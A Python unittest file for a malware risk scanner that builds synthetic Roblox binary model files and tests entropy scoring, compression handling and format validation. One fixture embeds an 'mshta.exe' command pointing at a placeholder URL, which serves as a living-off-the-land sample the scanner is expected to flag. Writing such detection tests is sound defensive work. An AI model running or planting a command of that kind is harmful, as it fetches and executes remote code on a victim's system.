import random
import struct
import tempfile
from pathlib import Path
import unittest

from ironshield.cache import ScanCache
from ironshield.file_formats import recognize_format, roblox_binary_layout
from ironshield.scanner import MalwareRiskScanner, ScannerConfig
from ironshield.scoring import build_file_profile


HEADER = b"<roblox!\x89\xff\r\n\x1a\n\x00\x00" + b"\x00" * 16


def chunk(kind, data, expanded=0):
    return struct.pack("<4sIII", kind, len(data) if expanded else 0, expanded or len(data), 0) + data


def fixture(compressed=True, extra=b""):
    data = random.Random(17).randbytes(8192) + extra
    # A valid LZ4 literal-only block; chunk property semantics are intentionally not decoded.
    length = len(data) - 15
    block = b"\xf0" + b"\xff" * (length // 255) + bytes([length % 255]) + data
    return HEADER + chunk(b"SSTR", block if compressed else data, len(data) if compressed else 0) + chunk(b"PRNT", b"\x00" * 5) + chunk(b"END\x00", b"</roblox>")


class RobloxContextTests(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        self.scanner = MalwareRiskScanner(ScannerConfig(cache_enabled=False, use_signature_check=False, suspicious_path_markers=()),
                                          cache=ScanCache(Path(self.temp.name) / "cache.json"))

    def test_compressed_model_retains_raw_entropy_and_reports_inspection_gap(self):
        finding = self.scanner.scan_bytes(fixture(), "model.rbxm", "model.rbxm")
        self.assertEqual((finding.raw_score, finding.risk_score), (20, 0))
        self.assertEqual(finding.file_profile["content_format"], "roblox_binary")
        self.assertEqual(finding.verdict, "Inspection limited")
        self.assertEqual(finding.inspection_status, "partial")
        self.assertIn("not decoded", finding.inspection_limits[0])

    def test_uncompressed_model_does_not_receive_compression_adjustment(self):
        finding = self.scanner.scan_bytes(fixture(False), "model.rbxm", "model.rbxm")
        self.assertEqual(finding.risk_score, 20)
        self.assertFalse(finding.file_profile["expected_compression"])

    def test_extension_alone_never_enables_compression_adjustment(self):
        finding = self.scanner.scan_bytes(random.Random(19).randbytes(8192), "model.rbxm", "model.rbxm")
        self.assertEqual(finding.risk_score, 20)
        self.assertIsNone(finding.file_profile["content_format"])
        self.assertEqual(finding.inspection_status, "partial")

    def test_renamed_model_still_reports_coverage_gap(self):
        finding = self.scanner.scan_bytes(fixture(), "model.bin", "model.bin")
        self.assertEqual(finding.risk_score, 0)
        self.assertEqual(finding.inspection_status, "partial")

    def test_recognized_model_advertised_as_image_keeps_mismatch_warning(self):
        finding = self.scanner.scan_bytes(fixture(), "model.png", "model.png")
        self.assertIn("file_type_mismatch", {r.code for r in finding.reasons})
        self.assertTrue(finding.is_suspicious)
        self.assertFalse(finding.file_profile["expected_compression"])

    def test_visible_command_evidence_prevents_compression_suppression(self):
        finding = self.scanner.scan_bytes(fixture(extra=b"\x00mshta.exe https://example.invalid/test\x00"), "model.rbxm", "model.rbxm")
        self.assertIn("living_off_land_chain", {r.code for r in finding.reasons})
        self.assertNotIn("expected_compression", {a.code for a in finding.score_adjustments})
        self.assertTrue(finding.is_suspicious)

    def test_truncated_trailing_and_unsupported_layouts_do_not_qualify(self):
        data = fixture()
        variants = [data[:32], data[:-1], data + b"trailing", data[:14] + b"\x01\x00" + data[16:],
                    data[:24] + b"\x01" + data[25:], data[:44] + b"\x01" + data[45:],
                    data[:32] + b"UNKN" + data[36:], data[:36] + struct.pack("<I", 0xffffffff) + data[40:]]
        for sample in variants:
            with self.subTest(length=len(sample)):
                self.assertIsNone(roblox_binary_layout(sample))

    def test_header_class_count_and_parent_count_must_match_framing(self):
        data = fixture()
        self.assertIsNone(roblox_binary_layout(data[:16] + struct.pack("<ii", 1, 1) + data[24:]))
        self.assertIsNone(roblox_binary_layout(data[:16] + struct.pack("<ii", -1, 1) + data[24:]))
        self.assertIsNone(roblox_binary_layout(HEADER + chunk(b"END\x00", b"</roblox>")))

    def test_chunk_count_budget_is_bounded_without_decompression(self):
        data = HEADER + chunk(b"META", b"") * 1024 + chunk(b"PRNT", b"\x00" * 5) + chunk(b"END\x00", b"</roblox>")
        self.assertIsNone(recognize_format(data))

    def test_prefix_only_model_cannot_enable_compression_adjustment(self):
        data = fixture()
        profile = build_file_profile("model.rbxm", ".rbxm", data, len(data) + 100, [])
        self.assertFalse(profile["expected_compression"])


if __name__ == "__main__":
    unittest.main()
